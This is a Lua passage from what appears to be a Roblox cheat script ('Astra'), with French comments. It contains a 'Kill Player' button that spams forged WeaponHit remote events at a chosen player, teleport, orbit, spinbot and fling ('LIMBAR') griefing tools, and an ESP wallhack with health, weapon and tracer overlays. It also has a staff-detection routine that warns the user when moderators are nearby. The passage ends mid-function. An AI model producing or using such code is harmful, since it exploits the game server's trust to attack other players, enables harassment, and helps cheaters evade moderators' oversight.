local SelectedOnlinePlayer = nil
local OnlinePlayerDropdown = nil

local function GetOnlinePlayerNames()
    local myRoot = getRoot()
    local entries = {}

    for _, player in ipairs(Players:GetPlayers()) do
        if player ~= LocalPlayer then
            local distance = math.huge
            local character = player.Character
            local root = character and character:FindFirstChild("HumanoidRootPart")

            if myRoot and root then
                distance = (root.Position - myRoot.Position).Magnitude
            end

            table.insert(entries, {
                Name = player.Name,
                Distance = distance
            })
        end
    end

    table.sort(entries, function(a, b)
        if a.Distance == b.Distance then
            return a.Name:lower() < b.Name:lower()
        end

        return a.Distance < b.Distance
    end)

    local names = {}

    for _, entry in ipairs(entries) do
        table.insert(names, entry.Name)
    end

    if #names == 0 then
        table.insert(names, "No players")
    end

    return names
end

local function RefreshOnlinePlayers()
    local names = GetOnlinePlayerNames()

    if OnlinePlayerDropdown and OnlinePlayerDropdown.Refresh then
        pcall(function()
            OnlinePlayerDropdown:Refresh(names)
        end)
    end

    if SelectedOnlinePlayer and not SelectedOnlinePlayer.Parent then
        SelectedOnlinePlayer = nil
    end
end

OnlinePlayerDropdown = OnlineTab:CreateDropdown({
    Name = "Sélectionner un joueur",
    Options = GetOnlinePlayerNames(),
    CurrentOption = {},
    MultipleOptions = false,
    Flag = "AstraOnlineTarget",

    Callback = function(Option)
        local playerName

        if typeof(Option) == "table" then
            playerName = Option[1]
        else
            playerName = Option
        end

        if not playerName or playerName == "No players" then
            SelectedOnlinePlayer = nil
            return
        end

        SelectedOnlinePlayer = Players:FindFirstChild(playerName)

        if SelectedOnlinePlayer then
            Notify("Online", "Cible → " .. SelectedOnlinePlayer.Name)
        end
    end
})

OnlineTab:CreateButton({
    Name = "Refresh liste",

    Callback = function()
        RefreshOnlinePlayers()
        Notify("Online", "Liste actualisée.")
    end
})

--====================================================
-- DODOBB
-- Envoie WeaponHit sur le joueur sélectionné
--====================================================

OnlineTab:CreateButton({
    Name = "Kill Player",

    Callback = function()
        local targetPlayer = SelectedOnlinePlayer

        if not targetPlayer then
            Notify("Kill Player", "Sélectionne un joueur.")
            return
        end

        local targetCharacter = targetPlayer.Character
        local targetHumanoid = targetCharacter and targetCharacter:FindFirstChildOfClass("Humanoid")
        local targetPart = targetCharacter and (
            targetCharacter:FindFirstChild("UpperTorso")
            or targetCharacter:FindFirstChild("Torso")
            or targetCharacter:FindFirstChild("HumanoidRootPart")
        )

        if not targetCharacter or not targetHumanoid or not targetPart then
            Notify("Kill Player", "Cible indisponible.")
            return
        end

        -- Arme la notification avant d'envoyer les WeaponHit.
        WatchTargetDeath(targetPlayer, targetHumanoid)

        local character = LocalPlayer.Character
        local backpack = LocalPlayer:FindFirstChildOfClass("Backpack")
        local weapon = (character and character:FindFirstChild("AK-47"))
            or (backpack and backpack:FindFirstChild("AK-47"))

        if not weapon then
            Notify("Kill Player", "AK-47 introuvable.")
            return
        end

        local ok, err = pcall(function()
            local Event = ReplicatedStorage.WeaponsSystem.Network.WeaponHit
            local NombreDeFois = 10

            for i = 1, NombreDeFois do
                Event:FireServer(
                    weapon,
                    {
                        p = targetPart.Position,
                        pid = 1,
                        part = targetPart,
                        d = 16.931896209717,
                        maxDist = 16.931484222412,
                        h = targetHumanoid,
                        m = targetPart.Material,
                        sid = 1,
                        t = 0.8868349010957,
                        n = Vector3.new(
                            -0.033323854207993,
                            -0.027340989559889,
                            -0.99907052516937
                        )
                    }
                )
            end
        end)

        if ok then
            Notify("Kill Player", "Started")
        else
            Notify("Kill Player", "Erreur : " .. tostring(err))
        end
    end
})

Players.PlayerAdded:Connect(function()
    task.delay(0.5, RefreshOnlinePlayers)
end)

Players.PlayerRemoving:Connect(function(player)
    if SelectedOnlinePlayer == player then
        SelectedOnlinePlayer = nil
    end

    task.delay(0.1, RefreshOnlinePlayers)
end)

--====================================================
-- INVENTORY VIEWER
--====================================================

local InventoryGui = nil

local function CloseInventoryGui()
    if InventoryGui then
        InventoryGui:Destroy()
        InventoryGui = nil
    end
end

local function ShowInventory(player)
    if not player then
        Notify("Inventaire", "Sélectionne un joueur.")
        return
    end

    CloseInventoryGui()

    local playerGui = LocalPlayer:WaitForChild("PlayerGui")

    local gui = Instance.new("ScreenGui")
    gui.Name = "ASTRA_INVENTORY"
    gui.ResetOnSpawn = false
    gui.IgnoreGuiInset = true
    gui.DisplayOrder = 9000
    gui.Parent = playerGui
    InventoryGui = gui

    local frame = Instance.new("Frame")
    frame.AnchorPoint = Vector2.new(0.5, 0.5)
    frame.Position = UDim2.fromScale(0.5, 0.5)
    frame.Size = UDim2.new(0, 350, 0, 420)
    frame.BackgroundColor3 = Color3.fromRGB(250, 250, 250)
    frame.BorderSizePixel = 0
    frame.Parent = gui

    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 12)
    corner.Parent = frame

    local stroke = Instance.new("UIStroke")
    stroke.Color = Color3.fromRGB(215, 215, 215)
    stroke.Thickness = 1
    stroke.Parent = frame

    local title = Instance.new("TextLabel")
    title.Position = UDim2.new(0, 16, 0, 10)
    title.Size = UDim2.new(1, -65, 0, 34)
    title.BackgroundTransparency = 1
    title.Text = "Inventaire • " .. player.Name
    title.TextColor3 = Color3.fromRGB(20, 20, 20)
    title.Font = Enum.Font.GothamBold
    title.TextSize = 16
    title.TextXAlignment = Enum.TextXAlignment.Left
    title.Parent = frame

    local close = Instance.new("TextButton")
    close.AnchorPoint = Vector2.new(1, 0)
    close.Position = UDim2.new(1, -10, 0, 10)
    close.Size = UDim2.new(0, 34, 0, 34)
    close.BackgroundColor3 = Color3.fromRGB(235, 235, 235)
    close.Text = "×"
    close.TextColor3 = Color3.fromRGB(25, 25, 25)
    close.Font = Enum.Font.GothamBold
    close.TextSize = 20
    close.Parent = frame

    local closeCorner = Instance.new("UICorner")
    closeCorner.CornerRadius = UDim.new(0, 8)
    closeCorner.Parent = close

    close.MouseButton1Click:Connect(CloseInventoryGui)

    local scroll = Instance.new("ScrollingFrame")
    scroll.Position = UDim2.new(0, 12, 0, 55)
    scroll.Size = UDim2.new(1, -24, 1, -67)
    scroll.BackgroundColor3 = Color3.fromRGB(245, 245, 245)
    scroll.BorderSizePixel = 0
    scroll.ScrollBarThickness = 4
    scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
    scroll.CanvasSize = UDim2.new()
    scroll.Parent = frame

    local scrollCorner = Instance.new("UICorner")
    scrollCorner.CornerRadius = UDim.new(0, 8)
    scrollCorner.Parent = scroll

    local layout = Instance.new("UIListLayout")
    layout.Padding = UDim.new(0, 6)
    layout.SortOrder = Enum.SortOrder.LayoutOrder
    layout.Parent = scroll

    local padding = Instance.new("UIPadding")
    padding.PaddingTop = UDim.new(0, 8)
    padding.PaddingBottom = UDim.new(0, 8)
    padding.PaddingLeft = UDim.new(0, 8)
    padding.PaddingRight = UDim.new(0, 8)
    padding.Parent = scroll

    local items = {}
    local seen = {}

    local function scan(container)
        if not container then
            return
        end

        for _, object in ipairs(container:GetChildren()) do
            if object:IsA("Tool") and not seen[object.Name] then
                seen[object.Name] = true
                table.insert(items, object.Name)
            end
        end
    end

    scan(player:FindFirstChild("Backpack"))
    scan(player.Character)

    table.sort(items, function(a, b)
        return a:lower() < b:lower()
    end)

    if #items == 0 then
        table.insert(items, "Aucun Tool visible")
    end

    for index, itemName in ipairs(items) do
        local item = Instance.new("TextLabel")
        item.LayoutOrder = index
        item.Size = UDim2.new(1, 0, 0, 34)
        item.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        item.BorderSizePixel = 0
        item.Text = "  " .. itemName
        item.TextColor3 = Color3.fromRGB(35, 35, 35)
        item.Font = Enum.Font.GothamMedium
        item.TextSize = 13
        item.TextXAlignment = Enum.TextXAlignment.Left
        item.Parent = scroll

        local itemCorner = Instance.new("UICorner")
        itemCorner.CornerRadius = UDim.new(0, 7)
        itemCorner.Parent = item
    end
end

OnlineTab:CreateButton({
    Name = "Inventaire",

    Callback = function()
        ShowInventory(SelectedOnlinePlayer)
    end
})

--====================================================
-- TP TO PLAYER
--====================================================

OnlineTab:CreateButton({
    Name = "TP → Joueur",

    Callback = function()
        if not SelectedOnlinePlayer then
            Notify("Online", "Sélectionne un joueur.")
            return
        end

        local myRoot = getRoot()
        local targetCharacter = SelectedOnlinePlayer.Character
        local targetRoot = targetCharacter and targetCharacter:FindFirstChild("HumanoidRootPart")

        if not myRoot or not targetRoot then
            Notify("Online", "Cible indisponible.")
            return
        end

        myRoot.CFrame = targetRoot.CFrame * CFrame.new(0, 0, 3)
    end
})

--====================================================
-- SPECTATE
--====================================================

local SpectateEnabled = false
local SpectateTarget = nil

local function StopSpectate()
    SpectateEnabled = false
    SpectateTarget = nil

    local camera = workspace.CurrentCamera
    local humanoid = getHumanoid()

    if camera and humanoid then
        camera.CameraSubject = humanoid
        camera.CameraType = Enum.CameraType.Custom
    end
end

local function StartSpectate(player)
    if not player then
        return false
    end

    local character = player.Character
    local humanoid = character and character:FindFirstChildOfClass("Humanoid")

    if not humanoid then
        return false
    end

    SpectateEnabled = true
    SpectateTarget = player

    local camera = workspace.CurrentCamera

    if camera then
        camera.CameraSubject = humanoid
        camera.CameraType = Enum.CameraType.Custom
    end

    return true
end

OnlineTab:CreateToggle({
    Name = "Spectate",
    CurrentValue = false,
    Flag = "AstraSpectate",

    Callback = function(Value)
        if Value then
            if not SelectedOnlinePlayer or not StartSpectate(SelectedOnlinePlayer) then
                Notify("Spectate", "Cible indisponible.")
                StopSpectate()
                return
            end

            Notify("Spectate", "ON → " .. SelectedOnlinePlayer.Name)
        else
            StopSpectate()
            Notify("Spectate", "OFF")
        end
    end
})

--====================================================
-- TROLL OPTIONS
--====================================================

OnlineTab:CreateSection("TROLL OPTION")

--====================================================
-- ORBIT
--====================================================

local OrbitEnabled = false
local OrbitRadius = 6
local OrbitSpeed = 1.5
local OrbitAngle = 0

OnlineTab:CreateToggle({
    Name = "Orbit Mode",
    CurrentValue = false,
    Flag = "AstraOrbit",

    Callback = function(Value)
        if Value and not SelectedOnlinePlayer then
            Notify("Orbit", "Sélectionne un joueur.")
            OrbitEnabled = false
            return
        end

        OrbitEnabled = Value
        OrbitAngle = 0

        Notify("Orbit", Value and "ON" or "OFF")
    end
})

OnlineTab:CreateSlider({
    Name = "Orbit Rayon",
    Range = {2, 30},
    Increment = 1,
    Suffix = " studs",
    CurrentValue = 6,
    Flag = "AstraOrbitRadius",

    Callback = function(Value)
        OrbitRadius = Value
    end
})

OnlineTab:CreateSlider({
    Name = "Orbit Vitesse",
    Range = {1, 100},
    Increment = 1,
    Suffix = "%",
    CurrentValue = 15,
    Flag = "AstraOrbitSpeed",

    Callback = function(Value)
        OrbitSpeed = Value / 10
    end
})

RunService.RenderStepped:Connect(function(deltaTime)
    if not OrbitEnabled then
        return
    end

    local target = SelectedOnlinePlayer
    local myRoot = getRoot()
    local targetCharacter = target and target.Character
    local targetRoot = targetCharacter and targetCharacter:FindFirstChild("HumanoidRootPart")

    if not myRoot or not targetRoot then
        return
    end

    OrbitAngle += OrbitSpeed * deltaTime

    local offset = Vector3.new(
        math.cos(OrbitAngle) * OrbitRadius,
        1.5,
        math.sin(OrbitAngle) * OrbitRadius
    )

    local position = targetRoot.Position + offset
    myRoot.CFrame = CFrame.lookAt(position, targetRoot.Position)
end)

--====================================================
-- SPINBOT
--====================================================

local SpinbotEnabled = false
local SpinbotAngle = 0

OnlineTab:CreateToggle({
    Name = "Spinbot",
    CurrentValue = false,
    Flag = "AstraSpinbot",

    Callback = function(Value)
        SpinbotEnabled = Value
        Notify("Spinbot", Value and "ON" or "OFF")
    end
})

RunService.RenderStepped:Connect(function(deltaTime)
    if not SpinbotEnabled or OrbitEnabled or CONFIG.FlyEnabled then
        return
    end

    local root = getRoot()

    if not root then
        return
    end

    SpinbotAngle += math.rad(900) * deltaTime

    local position = root.Position
    root.CFrame = CFrame.new(position) * CFrame.Angles(0, SpinbotAngle, 0)
end)


--====================================================
-- LIMBAR
--====================================================

local LimbarActive = false
local LimbarTarget = nil

local function StopLimbar()
    LimbarActive = false
    LimbarTarget = nil

    if touchFlingActive then
        StopTouchFling()
    end
end

OnlineTab:CreateButton({
    Name = "LIMBAR PLAYERS !",

    Callback = function()
        if LimbarActive then
            Notify("LIMBAR", "Déjà actif.")
            return
        end

        if not SelectedOnlinePlayer then
            Notify("LIMBAR", "Sélectionne un joueur.")
            return
        end

        LimbarActive = true
        LimbarTarget = SelectedOnlinePlayer

        StartTouchFling()
        Notify("LIMBAR", "ON → " .. LimbarTarget.Name)

        task.spawn(function()
            local startedAt = tick()

            while LimbarActive and tick() - startedAt < 10 do
                local target = LimbarTarget
                local targetCharacter = target and target.Character
                local targetRoot = targetCharacter and targetCharacter:FindFirstChild("HumanoidRootPart")
                local myRoot = getRoot()

                if targetRoot and myRoot then
                    myRoot.CFrame = CFrame.new(
                        targetRoot.Position + Vector3.new(0, 1, 0)
                    )
                end

                task.wait(0.05)
            end

            StopLimbar()
            Notify("LIMBAR", "Terminé.")
        end)
    end
})

OnlineTab:CreateButton({
    Name = "Stop LIMBAR",

    Callback = function()
        StopLimbar()
        Notify("LIMBAR", "OFF")
    end
})


--====================================================
-- ESP SYSTEM
--====================================================

-- ══════════════════════════════════════════════════════════════
--  ESP / TRACKALL  — VERSION ROBUSTE
-- ══════════════════════════════════════════════════════════════
local espOptions = { health = true, name = true, distance = true }
local espMaxDistance = 1200
local trackOn        = false
local tracersOn      = false
local tracerObjects  = {}
local STAFFDetectOn  = false
local playerSnapshots = {}
staffLocked     = staffLocked or {}
local espObjects      = {}
local espPending      = {}
local ensureESP       = nil

-- STAFF Detect ASTRA :
-- un joueur est STAFF uniquement si sa team correspond à CONFIG.STAFF_TEAM_NAME.
-- Valeur actuelle : "ST I Staff De astra".

-- Notifications STAFF proches
local staffNotificationsOn = false
local STAFF_NOTIFY_DISTANCE = 90
local STAFF_NOTIFY_COOLDOWN = 25
local STAFF_NOTIFY_SOUND_ID = 107089652181213
local staffNotifyLast = {}
local staffNotifyInside = {}

function isInfValue(v)
    return v == math.huge or v == -math.huge or v ~= v or tostring(v):lower():find("inf") ~= nil or v > 1e20
end

function isInfHumanoid(hum)
    if not hum then return false end
    return isInfValue(hum.Health) or isInfValue(hum.MaxHealth)
end

function formatHumanoidHP(hum)
    if not hum then
        return "0/0"
    end

    if isInfHumanoid(hum) then
        return "inf/inf"
    end

    return tostring(math.floor(hum.Health)) .. "/" .. tostring(math.floor(hum.MaxHealth))
end

function isSuspectedSTAFF(plr)
    if not plr or not plr.Parent then
        return false
    end

    local team = plr.Team
    local expectedTeamName = tostring(CONFIG.STAFF_TEAM_NAME or "ST I Staff De astra")

    local isStaff =
        team ~= nil
        and string.lower(tostring(team.Name)) == string.lower(expectedTeamName)

    if isStaff then
        staffLocked[plr.Name] = true
        return true
    end

    staffLocked[plr.Name] = nil
    return false
end

local function tryStaffProximityNotification(plr, dist)
    if not staffNotificationsOn or not STAFFDetectOn then return end
    if not plr or plr == LocalPlayer or not plr.Parent then return end

    local key = tostring(plr.UserId or plr.Name)
    local isStaff = staffLocked[plr.Name] == true or isSuspectedSTAFF(plr)

    if not isStaff then
        staffNotifyInside[key] = nil
        return
    end

    if not dist or dist <= 0 or dist > STAFF_NOTIFY_DISTANCE then
        staffNotifyInside[key] = nil
        return
    end

    if staffNotifyInside[key] then return end

    local now = tick()
    if staffNotifyLast[key] and (now - staffNotifyLast[key]) < STAFF_NOTIFY_COOLDOWN then
        staffNotifyInside[key] = true
        return
    end

    staffNotifyInside[key] = true
    staffNotifyLast[key] = now

    pcall(function()
        local sound = Instance.new("Sound")
        sound.SoundId = "rbxassetid://" .. tostring(STAFF_NOTIFY_SOUND_ID)
        sound.Volume = 1
        sound.Parent = game:GetService("SoundService")
        sound:Play()
        game:GetService("Debris"):AddItem(sound, 8)
    end)
    Notify("STAFF Detect", plr.Name .. " est en train de vous surveiller", 5)
end

local function cleanTracer(plr)
    local line = tracerObjects[plr.Name]
    if line then
        pcall(function() line:Remove() end)
        tracerObjects[plr.Name] = nil
    end
end

local function ensureTracer(plr)
    if not plr or plr == LP or plr == LocalPlayer or plr == Players.LocalPlayer then return nil end
    local line = tracerObjects[plr.Name]
    if line then return line end

    line = Drawing.new("Line")
    line.Visible = false
    line.Thickness = 1.5
    line.Transparency = 1
    tracerObjects[plr.Name] = line
    return line
end

local function getTracerColor(plr)
    if isSuspectedSTAFF(plr) then
        return Color3.fromHSV((tick() * 0.22) % 1, 1, 1)
    end
    if plr.Team then
        return plr.Team.TeamColor.Color
    end
    return Color3.fromRGB(255, 255, 255)
end

local function cleanESP(plr)
    cleanTracer(plr)
    local obj = espObjects[plr.Name]
    if not obj then return end

    espObjects[plr.Name] = nil

    if obj.conns then
        for _, c in pairs(obj.conns) do
            pcall(function() c:Disconnect() end)
        end
    end

    if obj.highlight then pcall(function() obj.highlight:Destroy() end) end
    if obj.billboard then pcall(function() obj.billboard:Destroy() end) end
    if obj.footBillboard then pcall(function() obj.footBillboard:Destroy() end) end
end

local function isESPValid(plr)
    local obj = espObjects[plr.Name]
    if not obj then return false end
    if not obj.highlight or not obj.highlight.Parent then return false end
    if not obj.billboard or not obj.billboard.Parent then return false end
    if not obj.footBillboard or not obj.footBillboard.Parent then return false end
    return true
end

local function setupESP(plr, char)
    cleanESP(plr)
    task.wait(0.35)

    if not char or not char.Parent then return end
    if plr.Character ~= char then return end

    local hrp = char:FindFirstChild("HumanoidRootPart")
    local hum = char:FindFirstChildOfClass("Humanoid")
    local head = char:FindFirstChild("Head")

    if not hrp or not hum or not head then
        task.wait(0.8)
        hrp = char:FindFirstChild("HumanoidRootPart")
        hum = char:FindFirstChildOfClass("Humanoid")
        head = char:FindFirstChild("Head")
    end

    if not hrp or not hum or not head then return end
    if hum.Health <= 0 and not isInfHumanoid(hum) then return end

    local obj = { conns = {}, highlight = nil, billboard = nil, footBillboard = nil }

    -- Glow propre sur le skin, sans grosse box UI.
    local hl = Instance.new("Highlight")
    hl.FillColor = Color3.fromRGB(255, 255, 255)
    hl.OutlineColor = Color3.fromRGB(255, 255, 255)
    hl.FillTransparency = 0.91
    hl.OutlineTransparency = 0.08
    hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
    hl.Parent = char
    obj.highlight = hl

    -- Nameplate compact : STAFF + pseudo + team colorée + distance + mini HP.
    local bb = Instance.new("BillboardGui")
    bb.Name = "TrackAllInfo"
    bb.Adornee = head
    bb.Size = UDim2.new(0, 175, 0, 70)
    bb.StudsOffset = Vector3.new(0, 1.15, 0)
    bb.AlwaysOnTop = true
    bb.MaxDistance = espMaxDistance
    bb.Parent = head
    obj.billboard = bb

    local holder = Instance.new("Frame")
    holder.Size = UDim2.new(1, 0, 1, 0)
    holder.BackgroundTransparency = 1
    holder.BorderSizePixel = 0
    holder.Parent = bb

    local staffVisualActive = false

    local lSTAFF = Instance.new("TextLabel")
    lSTAFF.Size = UDim2.new(1, 0, 0, 22)
    lSTAFF.Position = UDim2.new(0, 0, 0, 0)
    lSTAFF.BackgroundTransparency = 1
    lSTAFF.Text = "STAFF"
    lSTAFF.TextColor3 = Color3.fromRGB(255, 45, 45)
    lSTAFF.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    lSTAFF.TextStrokeTransparency = 0
    lSTAFF.TextScaled = false
    lSTAFF.TextSize = 19
    lSTAFF.Font = Enum.Font.GothamBlack
    lSTAFF.TextXAlignment = Enum.TextXAlignment.Center
    lSTAFF.Visible = false
    lSTAFF.Parent = holder

    local lName = Instance.new("TextLabel")
    lName.Size = UDim2.new(1, 0, 0, 15)
    lName.Position = UDim2.new(0, 0, 0, 0)
    lName.BackgroundTransparency = 1
    lName.Text = plr.Name
    lName.TextColor3 = Color3.fromRGB(245, 245, 245)
    lName.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    lName.TextStrokeTransparency = 0
    lName.TextScaled = false
    lName.TextSize = 12
    lName.Font = Enum.Font.GothamBold
    lName.TextXAlignment = Enum.TextXAlignment.Center
    lName.Visible = espOptions.name
    lName.Parent = holder

    local lTeam = Instance.new("TextLabel")
    lTeam.Size = UDim2.new(1, 0, 0, 12)
    lTeam.Position = UDim2.new(0, 0, 0, 14)
    lTeam.BackgroundTransparency = 1
    lTeam.Text = ""
    lTeam.TextColor3 = Color3.fromRGB(190, 190, 190)
    lTeam.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    lTeam.TextStrokeTransparency = 0.08
    lTeam.TextScaled = false
    lTeam.TextSize = 10
    lTeam.Font = Enum.Font.GothamBold
    lTeam.TextXAlignment = Enum.TextXAlignment.Center
    lTeam.Visible = true
    lTeam.Parent = holder

    local lDist = Instance.new("TextLabel")
    lDist.Size = UDim2.new(1, 0, 0, 11)
    lDist.Position = UDim2.new(0, 0, 0, 26)
    lDist.BackgroundTransparency = 1
    lDist.Text = "0m"
    lDist.TextColor3 = Color3.fromRGB(185, 185, 185)
    lDist.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    lDist.TextStrokeTransparency = 0.12
    lDist.TextScaled = false
    lDist.TextSize = 10
    lDist.Font = Enum.Font.Gotham
    lDist.TextXAlignment = Enum.TextXAlignment.Center
    lDist.Visible = espOptions.distance
    lDist.Parent = holder

    local hpBg = Instance.new("Frame")
    hpBg.Name = "HPBackground"
    hpBg.AnchorPoint = Vector2.new(0.5, 0)
    hpBg.Position = UDim2.new(0.5, 0, 0, 40)
    hpBg.Size = UDim2.new(0, 82, 0, 4)
    hpBg.BackgroundColor3 = Color3.fromRGB(18, 18, 18)
    hpBg.BackgroundTransparency = 0.16
    hpBg.BorderSizePixel = 0
    hpBg.Visible = espOptions.health
    hpBg.Parent = holder

    local hpStroke = Instance.new("UIStroke")
    hpStroke.Color = Color3.fromRGB(0, 0, 0)
    hpStroke.Thickness = 1
    hpStroke.Transparency = 0.18
    hpStroke.Parent = hpBg

    local hpBar = Instance.new("Frame")
    hpBar.Name = "HPFill"
    hpBar.Position = UDim2.new(0, 0, 0, 0)
    hpBar.Size = UDim2.new(1, 0, 1, 0)
    hpBar.BackgroundColor3 = Color3.fromRGB(40, 210, 90)
    hpBar.BorderSizePixel = 0
    hpBar.Parent = hpBg

    -- Armes sous les pieds : uniquement pour la team Civil, et on ignore les items basiques.
    local footBb = Instance.new("BillboardGui")
    footBb.Name = "TrackAllWeapons"
    footBb.Adornee = hrp
    footBb.Size = UDim2.new(0, 170, 0, 18)
    footBb.StudsOffset = Vector3.new(0, -2.85, 0)
    footBb.AlwaysOnTop = true
    footBb.MaxDistance = espMaxDistance
    footBb.Enabled = false
    footBb.Parent = hrp
    obj.footBillboard = footBb

    local weaponLabel = Instance.new("TextLabel")
    weaponLabel.Size = UDim2.new(1, 0, 1, 0)
    weaponLabel.BackgroundTransparency = 1
    weaponLabel.Text = ""
    weaponLabel.TextColor3 = Color3.fromRGB(245, 245, 245)
    weaponLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    weaponLabel.TextStrokeTransparency = 0.05
    weaponLabel.TextScaled = false
    weaponLabel.TextSize = 10
    weaponLabel.Font = Enum.Font.GothamBold
    weaponLabel.TextXAlignment = Enum.TextXAlignment.Center
    weaponLabel.Parent = footBb

    local ignoredItems = {
        ["clé de voiture"] = true,
        ["cle de voiture"] = true,
        ["papiers"] = true,
        ["phone"] = true,
        ["sac de sport"] = true,
    }

    local function cleanItemName(name)
        name = tostring(name or ""):gsub("^%s+", ""):gsub("%s+$", "")
        return name
    end

    local function isIgnoredItem(name)
        local n = string.lower(cleanItemName(name))
        return ignoredItems[n] == true
    end

    local function isCivilTeam()
        return plr.Team and plr.Team.Name == "Civil"
    end

    local function getTeamName()
        if plr.Team and plr.Team.Name then
            return plr.Team.Name
        end
        return "Sans team"
    end

    local function getTeamColor()
        local ok, c = pcall(function()
            return plr.TeamColor.Color
        end)
        if ok and c then return c end
        return Color3.fromRGB(190, 190, 190)
    end

    local function collectWeapons()
        if not isCivilTeam() then return "" end

        local found = {}
        local seen = {}

        local function scan(container)
            if not container then return end
            for _, item in ipairs(container:GetChildren()) do
                if item:IsA("Tool") then
                    local name = cleanItemName(item.Name)
                    if name ~= "" and not isIgnoredItem(name) and not seen[name] then
                        seen[name] = true
                        table.insert(found, name)
                    end
                end
            end
        end

        scan(plr:FindFirstChild("Backpack"))
        scan(plr.Character)

        if #found == 0 then return "" end
        if #found > 3 then
            return found[1] .. " • " .. found[2] .. " • " .. found[3] .. " +" .. tostring(#found - 3)
        end

        return table.concat(found, " • ")
    end

    local function updateTeamLabel()
        lTeam.Text = getTeamName()
        lTeam.TextColor3 = getTeamColor()
    end

    local function getHealthColor(ratio)
        if ratio <= 0.30 then
            return Color3.fromRGB(255, 65, 65)
        elseif ratio <= 0.60 then
            return Color3.fromRGB(255, 205, 55)
        else
            return Color3.fromRGB(45, 215, 95)
        end
    end

    local function getDistanceScale(dist)
        if not dist then return 1 end
        local t = math.clamp((dist - 25) / 520, 0, 1)
        return 1 - (t * 0.62)
    end

    local function refreshESPLayout(dist)
        local ok, size = pcall(function()
            return char:GetExtentsSize()
        end)
        if not ok or not size then return end

        local scale = getDistanceScale(dist)
        local fade = math.clamp(((dist or 0) - 120) / 650, 0, 1)
        local staffH = staffVisualActive and math.max(16, math.floor(22 * scale + 0.5)) or 0

        local width = math.max(82, math.floor((136 + size.X * 8) * scale))
        local height = math.max(34, math.floor((50 * scale) + staffH))
        local nameSize = math.max(8, math.floor(12 * scale + 0.5))
        local teamSize = math.max(7, math.floor(10 * scale + 0.5))
        local distSize = math.max(7, math.floor(10 * scale + 0.5))
        local staffSize = math.max(12, math.floor(19 * scale + 0.5))
        local hpW = math.max(34, math.floor(82 * scale))
        local hpH = math.max(2, math.floor(4 * scale + 0.5))
        local nameH = math.max(11, nameSize + 3)
        local teamH = math.max(9, teamSize + 2)
        local distH = math.max(8, distSize + 2)
        local y = staffH

        bb.Size = UDim2.new(0, width, 0, height)
        bb.StudsOffset = Vector3.new(0, math.clamp(size.Y * 0.34, 1.0, 1.55), 0)

        lSTAFF.Size = UDim2.new(1, 0, 0, staffH)
        lSTAFF.TextSize = staffSize
        lSTAFF.TextTransparency = fade * 0.08
        lSTAFF.TextStrokeTransparency = fade * 0.18

        lName.Position = UDim2.new(0, 0, 0, y)
        lName.Size = UDim2.new(1, 0, 0, nameH)
        lName.TextSize = nameSize
        lName.TextTransparency = fade * 0.18
        lName.TextStrokeTransparency = fade * 0.32
        y += nameH - 1

        lTeam.Position = UDim2.new(0, 0, 0, y)
        lTeam.Size = UDim2.new(1, 0, 0, teamH)
        lTeam.TextSize = teamSize
        lTeam.TextTransparency = fade * 0.22
        lTeam.TextStrokeTransparency = 0.08 + (fade * 0.34)
        y += teamH - 1

        lDist.Position = UDim2.new(0, 0, 0, y)
        lDist.Size = UDim2.new(1, 0, 0, distH)
        lDist.TextSize = distSize
        lDist.TextTransparency = fade * 0.26
        lDist.TextStrokeTransparency = 0.12 + (fade * 0.38)
        y += distH + 2

        hpBg.Position = UDim2.new(0.5, 0, 0, y)
        hpBg.Size = UDim2.new(0, hpW, 0, hpH)
        hpBg.BackgroundTransparency = 0.16 + (fade * 0.34)
        hpStroke.Transparency = 0.18 + (fade * 0.38)
        hpBar.BackgroundTransparency = fade * 0.18

        local footW = math.max(70, math.floor(165 * scale))
        local footH = math.max(12, math.floor(18 * scale))
        local footSize = math.max(8, math.floor(10 * scale + 0.5))
        footBb.Size = UDim2.new(0, footW, 0, footH)
        footBb.StudsOffset = Vector3.new(0, -math.clamp(size.Y * 0.58, 2.55, 4.0), 0)
        weaponLabel.TextSize = footSize
        weaponLabel.TextTransparency = fade * 0.28
        weaponLabel.TextStrokeTransparency = 0.05 + (fade * 0.45)

        if staffVisualActive then
            hl.FillTransparency = 0.66 + (fade * 0.08)
            hl.OutlineTransparency = 0.01 + (fade * 0.18)
        else
            hl.FillTransparency = 0.91 + (fade * 0.06)
            hl.OutlineTransparency = 0.08 + (fade * 0.48)
        end
    end

    local function updateHealthBar()
        if not hum or not hum.Parent or not hpBar or not hpBar.Parent then return end

        if isInfHumanoid(hum) then
            hpBar.Size = UDim2.new(1, 0, 1, 0)
            hpBar.BackgroundColor3 = Color3.fromRGB(255, 65, 65)
            return
        end

        local maxHp = math.max(hum.MaxHealth, 1)
        local ratio = math.clamp(hum.Health / maxHp, 0, 1)

        hpBar.Size = UDim2.new(ratio, 0, 1, 0)
        hpBar.BackgroundColor3 = getHealthColor(ratio)
    end

    local function setStaffVisual(enabled)
        staffVisualActive = enabled == true
        lSTAFF.Visible = staffVisualActive

        if enabled then
            -- Aura rouge forte : visible même si le joueur a rendu son skin invisible.
            hl.Enabled = true
            hl.FillColor = Color3.fromRGB(255, 25, 25)
            hl.OutlineColor = Color3.fromRGB(255, 80, 80)
            hl.FillTransparency = 0.66
            hl.OutlineTransparency = 0.01

            lSTAFF.TextColor3 = Color3.fromRGB(255, 45, 45)
            lName.TextColor3 = Color3.fromRGB(255, 95, 95)
            lDist.TextColor3 = Color3.fromRGB(255, 155, 155)
            hpStroke.Color = Color3.fromRGB(255, 70, 70)
        else
            hl.FillColor = Color3.fromRGB(255, 255, 255)
            hl.OutlineColor = Color3.fromRGB(255, 255, 255)
            hl.FillTransparency = 0.91
            hl.OutlineTransparency = 0.08

            lName.TextColor3 = Color3.fromRGB(245, 245, 245)
            lDist.TextColor3 = Color3.fromRGB(185, 185, 185)
            hpStroke.Color = Color3.fromRGB(0, 0, 0)
        end
    end

    table.insert(obj.conns, hum.Died:Connect(function()
        task.wait(0.1)
        cleanESP(plr)

        -- TrackAll reste actif après mort/respawn : on réattend le nouveau Character.
        if trackOn and plr.Parent then
            task.spawn(function()
                local nextChar = nil

                if plr.Character and plr.Character ~= char then
